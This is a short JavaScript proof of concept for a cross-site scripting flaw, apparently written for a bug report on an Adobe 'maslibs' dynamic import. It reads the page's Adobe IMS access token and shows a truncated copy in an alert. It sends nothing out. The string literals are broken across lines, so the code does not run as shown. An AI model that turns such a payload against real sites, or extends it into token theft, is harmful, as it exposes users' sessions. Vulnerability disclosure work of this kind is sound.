// XSS PoC - maslibs dynamic import hijacking
(function() {
  try {
    var token = '';
    if (window.adobeIMS && window.adobeIMS.getAccessToken) {
      var t = window.adobeIMS.getAccessToken();
      if (t && t.token) token = t.token.substring(0, 20) + '...';
    }
    alert('XSS on ' + document.domain + '
IMS Token: ' + (token || 'not logged in'));
  } catch(e) {
    alert('XSS on ' + document.domain + '
(Error: ' + e.message + ')');
  }
})();
